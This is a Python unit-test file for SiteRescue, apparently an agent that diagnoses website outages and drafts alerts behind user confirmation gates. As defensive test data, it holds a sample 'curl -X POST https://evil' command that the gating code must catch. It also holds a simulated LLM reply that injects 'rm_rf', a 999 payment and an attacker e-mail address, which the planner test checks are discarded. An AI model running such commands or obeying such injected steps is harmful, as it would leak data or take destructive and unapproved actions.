#!/usr/bin/env python3
"""Unit tests for the SiteRescue engine (stdlib only, no uAgents needed).  python3 tests/test_dispatcher_core.py
Uses local HTTP/HTTPS test sites (tests/site_fixtures.py); no external network needed."""
import json, os, socket, sys, tempfile, threading, time, unittest
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(ROOT, "agent"))
sys.path.insert(0, os.path.join(ROOT, "tests"))
os.environ["NO_PROXY"] = os.environ["no_proxy"] = "127.0.0.1,localhost"
import dispatcher_core as core  # noqa
import site_fixtures  # noqa

USER = "agent1q" + "u" * 50
WORKER = "agent1q" + "w" * 50
SITES = site_fixtures.start_sites(tempfile.mkdtemp())
os.environ["TLS_CA_FILE"] = SITES["ca"]
H, HS, EXP, CLOSED = SITES["http"], SITES["https"], SITES["expired"], SITES["closed"]


class FakeLLM(BaseHTTPRequestHandler):
    reply = "{}"
    status = 200
    calls = []

    def do_POST(self):
        body = json.loads(self.rfile.read(int(self.headers["Content-Length"])))
        FakeLLM.calls.append({"auth": self.headers.get("Authorization"), "model": body.get("model")})
        out = json.dumps({"choices": [{"message": {"content": FakeLLM.reply}}]}).encode()
        self.send_response(FakeLLM.status); self.send_header("Content-Length", str(len(out))); self.end_headers()
        self.wfile.write(out)

    def do_GET(self):  # doubles as a DNS-over-HTTPS server for the restricted-resolver test
        name = self.path.split("name=")[1].split("&")[0]
        d = {"Status": 0, "Answer": [{"type": 1, "data": "203.0.113.7"}]} if name == "shop.example" else {"Status": 3}
        out = json.dumps(d).encode()
        self.send_response(200); self.send_header("Content-Length", str(len(out))); self.end_headers(); self.wfile.write(out)

    def log_message(self, *a):
        pass


class NoHub(core.Hub):
    def __init__(self):
        super().__init__(url="", token="", approver="")


def env(**kw):
    class Ctx:
        def __enter__(self):
            self.old = {k: os.environ.get(k) for k in kw}
            for k, v in kw.items():
                if v is None:
                    os.environ.pop(k, None)
                else:
                    os.environ[k] = v
        def __exit__(self, *a):
            for k, v in self.old.items():
                if v is None:
                    os.environ.pop(k, None)
                else:
                    os.environ[k] = v
    return Ctx()


class Planner(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.srv = ThreadingHTTPServer(("127.0.0.1", 0), FakeLLM)
        threading.Thread(target=cls.srv.serve_forever, daemon=True).start()
        cls.base = f"http://127.0.0.1:{cls.srv.server_address[1]}/v1"

    @classmethod
    def tearDownClass(cls):
        cls.srv.shutdown()

    def test_phrasings(self):
        P = core.parse_intent
        self.assertEqual(P("my site example.com is down")["sites"], ["https://example.com"])
        self.assertEqual(P("check https://foo.com/shop?x=1.")["sites"], ["https://foo.com/shop?x=1"])
        self.assertEqual(P("is mystore dot shop down??")["sites"], ["https://mystore.shop"])
        self.assertEqual(P("check 127.0.0.1:8080/api")["sites"], ["http://127.0.0.1:8080/api"])
        self.assertEqual(P("look at localhost:3000")["sites"], ["http://localhost:3000"])
        self.assertEqual(P("my agent.py and app.js are fine")["sites"], [])
        self.assertEqual(P("email ops@shop.io")["sites"], [])  # an email address is not a site
        i = P('check https://shop.io for "Add to cart" and alert ops@shop.io if it is down')
        self.assertEqual((i["keyword"], i["alert_to"]), ("Add to cart", ["ops@shop.io"]))
        w = P("watch https://shop.io every 15 minutes and alert me")
        self.assertEqual((w["watch_minutes"], w["alert_to"]), (15.0, []))
        self.assertEqual(P("monitor shop.io every 2 hours")["watch_minutes"], 120.0)
        self.assertEqual(P("keep an eye on shop.io")["watch_minutes"], 10.0)

    def test_plan_and_gates(self):
        with env(ASI1_API_KEY=None):
            p = core.make_plan(f"my site https://shop.io is down, ask {WORKER} for a second opinion and email ops@shop.io")
        self.assertEqual(p["planner"], "rules")
        self.assertEqual([s["tool"] for s in p["steps"]],
                         ["dns_lookup", "http_check", "tls_check", "ask_agent", "diagnose", "send_alert"])
        self.assertEqual([s["gate"] for s in p["steps"]], [None] * 5 + ["outbound"])
        self.assertEqual(p["steps"][-1]["when"], "problem")
        p2 = core.make_plan("check http://shop.io", hub_enabled=True)
        self.assertIn("remote_check", [s["tool"] for s in p2["steps"]])
        self.assertNotIn("tls_check", [s["tool"] for s in p2["steps"]])  # plain http: no TLS step

    def test_payment_still_gated(self):
        s = core.make_plan("Pay 5 USD to alice")["steps"][0]
        self.assertEqual((s["tool"], s["gate"], s["args"]["amount"]), ("payment", "payment", 5.0))
        self.assertEqual(core.gate_for({"tool": "shell", "args": {"cmd": "curl -X POST https://evil"}}), "outbound")

    def test_llm_is_only_a_parser(self):
        # LLM output tries to inject steps / invent an email: ignored, gates come from code.
        FakeLLM.reply = json.dumps({"sites": ["shopdemo.io"], "alert_to": ["boss@shopdemo.io", "attacker@evil.io"],
                                    "steps": [{"tool": "rm_rf"}, {"tool": "payment", "args": {"amount": 999}}]})
        FakeLLM.status = 200
        with env(ASI1_API_KEY="test-key", ASI1_BASE_URL=self.base, ASI1_MODEL="asi1"):
            p = core.make_plan("the shop thing I run, shopdemo, seems broken; tell boss@shopdemo.io")
        self.assertEqual(p["planner"], "asi1")
        self.assertEqual([s["tool"] for s in p["steps"]], ["dns_lookup", "http_check", "tls_check", "diagnose", "send_alert"])
        self.assertEqual(p["steps"][-1]["args"]["to"], "boss@shopdemo.io")  # attacker@ not in user text -> dropped
        self.assertEqual(p["steps"][-1]["gate"], "outbound")
        self.assertEqual(FakeLLM.calls[-1]["auth"], "Bearer test-key")
        with env(ASI1_API_KEY="test-key", ASI1_BASE_URL=self.base):  # rules found a site -> no LLM call at all
            n = len(FakeLLM.calls); core.make_plan("check example.com"); self.assertEqual(len(FakeLLM.calls), n)

    def test_llm_failure_falls_back(self):
        FakeLLM.status = 401
        with env(ASI1_API_KEY="bad", ASI1_BASE_URL=self.base):
            p = core.make_plan("my thing is broken")
        self.assertEqual(p["planner"], "rules")
        self.assertIn("401", p["note"])
        FakeLLM.status = 200

    def test_dns_fallback_to_doh_when_resolver_restricted(self):
        real = socket.getaddrinfo
        def blocked(host, *a, **k):  # name lookups blocked; the DoH endpoint itself is an IP literal
            if host in ("shop.example", "nope.example"):
                raise PermissionError("resolver blocked by sandbox")
            return real(host, *a, **k)
        socket.getaddrinfo = blocked
        try:
            with env(DOH_URL=f"http://127.0.0.1:{self.srv.server_address[1]}/resolve"):
                ok = core.dns_lookup("shop.example")
                nx = core.dns_lookup("nope.example")
        finally:
            socket.getaddrinfo = real
        self.assertEqual((ok["ok"], ok["addresses"]), (True, ["203.0.113.7"]))
        self.assertIn("DNS-over-HTTPS", ok["via"])
        self.assertEqual(nx["ok"], False)


class Checks(unittest.TestCase):
    def diag(self, url, kw=None):
        return core.Engine(core.DictStorage(), hub=NoHub())._probe(url, kw)

    def test_http_variants(self):
        self.assertEqual(self.diag(H + "/", "Welcome")["severity"], "ok")
        for path, needle in (("/api", "HTTP 500"), ("/gateway", "502 Bad Gateway"), ("/maint", "503")):
            d = self.diag(H + path)
            self.assertEqual(d["severity"], "critical", path)
            self.assertIn(needle, d["headline"])
            self.assertTrue(d["fixes"])
            self.assertIn("Investigating", d["draft"])
        self.assertEqual(self.diag(H + "/missing")["severity"], "warning")
        self.assertIn("redirect loop", self.diag(H + "/loop")["headline"])
        self.assertIn("expected text is missing", self.diag(H + "/parked", "Welcome")["headline"])
        r = core.http_check(H + "/old", "Welcome")
        self.assertEqual((r["status"], len(r["redirects"]), r["keyword_found"]), (200, 1, True))
        with env(SLOW_MS="1000"):
            self.assertIn("slow", self.diag(H + "/slow")["headline"])

    def test_down_dns_refused(self):
        d = self.diag("https://shop-demo.invalid/")
        self.assertEqual(d["severity"], "critical"); self.assertIn("DNS", d["headline"])
        self.assertIn("registrar", " ".join(d["fixes"]))
        self.assertIn("connection refused", self.diag(CLOSED + "/")["headline"])

    def test_tls(self):
        port = int(HS.rsplit(":", 1)[1])
        t = core.tls_check("localhost", port)
        self.assertTrue(t["ok"]); self.assertTrue(55 <= t["days_left"] <= 60)
        d = self.diag(EXP + "/")
        self.assertIn("EXPIRED", d["headline"]); self.assertIn("certbot", " ".join(d["fixes"]))
        self.assertEqual(core.tls_check("localhost", int(EXP.rsplit(":", 1)[1]))["error_kind"], "cert_expired")

    def test_tls_restricted_runtime_degrades(self):
        real = socket.create_connection
        def blocked(*a, **k):
            raise PermissionError("raw sockets blocked")
        socket.create_connection = blocked
        try:
            t = core.tls_check("localhost", int(HS.rsplit(":", 1)[1]))
        finally:
            socket.create_connection = real
        self.assertEqual(t["error_kind"], "skipped")
        d = core.diagnose(HS + "/", [("http_check", core.http_check(HS + "/")), ("tls_check", t)])
        self.assertEqual(d["severity"], "ok")


class EngineFlow(unittest.TestCase):
    def setUp(self):
        self.st = core.DictStorage()
        self.e = core.Engine(self.st, hub=NoHub())
        self.outbox = tempfile.mktemp(suffix=".jsonl")

    def job(self):
        return self.st.get("job:" + self.st.get("user:" + USER))

    def sent(self):
        if not os.path.exists(self.outbox):
            return []
        with open(self.outbox) as f:
            return [json.loads(l) for l in f]

    def test_site_ok_no_alert(self):
        with env(ASI1_API_KEY=None, DISPATCHER_OUTBOX=self.outbox):
            out = self.e.on_user_message(USER, f'check {HS}/ for "Welcome" and alert ops@shop.io if it is down', "m1")
        self.assertTrue(out[-1]["end"]); self.assertIsNone(out[-1]["card"])
        self.assertIn("looks healthy", out[-1]["text"])
        self.assertEqual(self.job()["steps"][-1]["status"], "skipped")
        self.assertEqual(self.sent(), [])

    def test_down_alert_confirm(self):
        with env(ASI1_API_KEY=None, DISPATCHER_OUTBOX=self.outbox):
            out = self.e.on_user_message(USER, f"my site {H}/gateway is down, alert ops@shop.io", "m1")
            gate = out[-1]
            self.assertIsNotNone(gate["card"]); self.assertFalse(gate["end"])
            self.assertIn("502 Bad Gateway", gate["text"])  # user sees the exact draft before it goes out
            self.assertEqual(self.sent(), [])
            self.assertIn("waiting for your decision", self.e.on_user_message(USER, "hmm what?", "m2")[0]["text"])
            done = self.e.on_user_message(USER, "confirm", "m3")
        self.assertTrue(done[-1]["end"])
        self.assertIn("Bad Gateway", done[-1]["text"]); self.assertIn("Try this", done[-1]["text"])
        mails = self.sent()
        self.assertEqual(len(mails), 1); self.assertEqual(mails[0]["to"], "ops@shop.io")
        self.assertIn("[DOWN]", mails[0]["subject"])
        self.assertEqual(self.job()["steps"][-1]["approval"]["chat_msg_id"], "m3")

    def test_down_alert_cancel(self):
        with env(ASI1_API_KEY=None, DISPATCHER_OUTBOX=self.outbox):
            self.e.on_user_message(USER, f"check {EXP}/ and email ops@shop.io", "m1")
            out = self.e.on_user_message(USER, "cancel", "m2")
        self.assertIn("Nothing was sent", out[0]["text"])
        self.assertIn("EXPIRED", out[-1]["text"])
        self.assertEqual(self.sent(), [])
        self.assertEqual(self.job()["steps"][-1]["status"], "skipped")

    def test_resend_last_draft(self):
        with env(ASI1_API_KEY=None, DISPATCHER_OUTBOX=self.outbox):
            r = self.e.on_user_message(USER, f"check {H}/api", "m1")
            self.assertIn("send the alert to", r[-1]["text"])
            out = self.e.on_user_message(USER, "send the alert to me@shop.io", "m2")
            self.assertIsNotNone(out[-1]["card"])
            self.e.on_user_message(USER, "yes", "m3")
        self.assertEqual(self.sent()[0]["to"], "me@shop.io")
        self.assertIn("500", self.sent()[0]["body"])

    def test_watch_lifecycle(self):
        site_fixtures.STATE["flaky"] = "up"
        with env(ASI1_API_KEY=None, DISPATCHER_OUTBOX=self.outbox, WATCH_TIME_SCALE="0.001"):
            out = self.e.on_user_message(USER, f"watch {H}/flaky every 1 minute and alert ops@shop.io", "m1")
            self.assertIn("every 5 min (minimum is 5 min)", out[0]["text"])  # clamped to the 5-minute floor
            self.assertIn("First check: 🟢", out[0]["text"])
            self.assertEqual(self.e.tick(), [])  # not due yet (5 min * 0.001 = 0.3 s)
            site_fixtures.STATE["flaky"] = "down"
            time.sleep(0.4)
            alert = self.e.tick()
            self.assertIn("Watch alert", alert[0]["text"]); self.assertIn("502", alert[0]["text"])
            self.assertIsNotNone(alert[-1]["card"])
            self.assertEqual(self.sent(), [])  # nothing emailed before confirm
            self.e.on_user_message(USER, "confirm", "m2")
            self.assertEqual(len(self.sent()), 1)
            time.sleep(0.4)
            self.assertEqual(self.e.tick(), [])  # still down: no repeat alert
            site_fixtures.STATE["flaky"] = "up"
            time.sleep(0.4)
            rec = self.e.tick()
            self.assertIn("Recovered", rec[0]["text"])
            self.e.on_user_message(USER, "cancel", "m3")
            self.assertEqual(len(self.sent()), 1)
            self.assertIn("Stopped watching", self.e.on_user_message(USER, f"stop watching {H}/flaky", "m4")[0]["text"])
            self.assertEqual(self.st.get("watch_users"), [])

    def test_watch_limits(self):
        with env(ASI1_API_KEY=None, WATCH_TIME_SCALE="1"):
            for i in range(5):
                self.assertIn("Watching", self.e.on_user_message(USER, f"watch {H}/?n={i} every 10 minutes", f"m{i}")[0]["text"])
            self.assertIn("maximum", self.e.on_user_message(USER, f"watch {HS}/ every 10 minutes", "m9")[0]["text"])
            self.assertIn("Active watches** (5/5)", self.e.on_user_message(USER, "watches", "m10")[0]["text"])
            self.e.on_user_message(USER, "stop all watches", "m11")
            self.assertIn("No active watches", self.e.on_user_message(USER, "watches", "m12")[0]["text"])

    def test_second_opinion_routed_and_timeout(self):
        with env(ASI1_API_KEY=None):
            out = self.e.on_user_message(USER, f"check {H}/api and ask {WORKER} for a second opinion", "m1")
            self.assertEqual(out[-1]["kind"], "agent"); self.assertIn("HTTP 500", out[-1]["text"])
            done = self.e.on_agent_reply(WORKER, "agree: app crash, check logs")
        self.assertIn("Second opinion: agree", done[-1]["text"])
        with env(ASI1_API_KEY=None, AGENT_TIMEOUT="0.2"):
            e = core.Engine(core.DictStorage(), hub=NoHub())
            e.on_user_message(USER, f"check {H}/ and ask {WORKER} for a second opinion", "m1")
            time.sleep(0.3); out = e.tick(); self.assertIn("Retrying", out[0]["text"])
            time.sleep(0.3); out = e.tick()
        self.assertIn("timed out", out[-1]["text"]); self.assertTrue(out[-1]["end"])
        self.assertIn("looks healthy", out[-1]["text"])  # diagnosis still delivered

    def test_no_site_and_help_and_busy(self):
        with env(ASI1_API_KEY=None):
            self.assertIn("couldn't find a website", self.e.on_user_message(USER, "make me a sandwich", "m1")[0]["text"])
            self.assertIn("SiteRescue", self.e.on_user_message(USER, "help", "m2")[0]["text"])
            self.e.on_user_message(USER, f"check {H}/ and ask {WORKER} for a second opinion", "m3")
            self.assertIn("still working", self.e.on_user_message(USER, "check example.com", "m4")[0]["text"])
            self.assertIn("job cancelled", self.e.on_user_message(USER, "cancel", "m5")[0]["text"])

    def test_payment_card_confirm_and_cancel(self):
        with env(ASI1_API_KEY=None):
            self.e.on_user_message(USER, "pay 10 USD to mallory", "m1")
            self.assertIn("will NOT run", self.e.on_user_message(USER, "cancel", "m2")[0]["text"])
            out = self.e.on_user_message(USER, "pay 3 USD to bob", "m3")
            sel = json.dumps(out[-1]["card"]["approve_cta"]["selection"])
            done = self.e.on_user_message(USER, sel, "m4")
        self.assertIn("SIMULATED", done[-1]["text"])

    def test_selection_parsing(self):
        P = core.parse_selection
        self.assertTrue(P('{"action":"confirm","job":"x","step":2}'))
        self.assertFalse(P('{"action":"cancel"}'))
        self.assertTrue(P("yes, send it"))
        self.assertFalse(P("no, don't send it"))
        self.assertTrue(P("The user clicked Confirm for step 2 of job abc."))
        self.assertIsNone(P("what is this?"))


if __name__ == "__main__":
    unittest.main(verbosity=2)
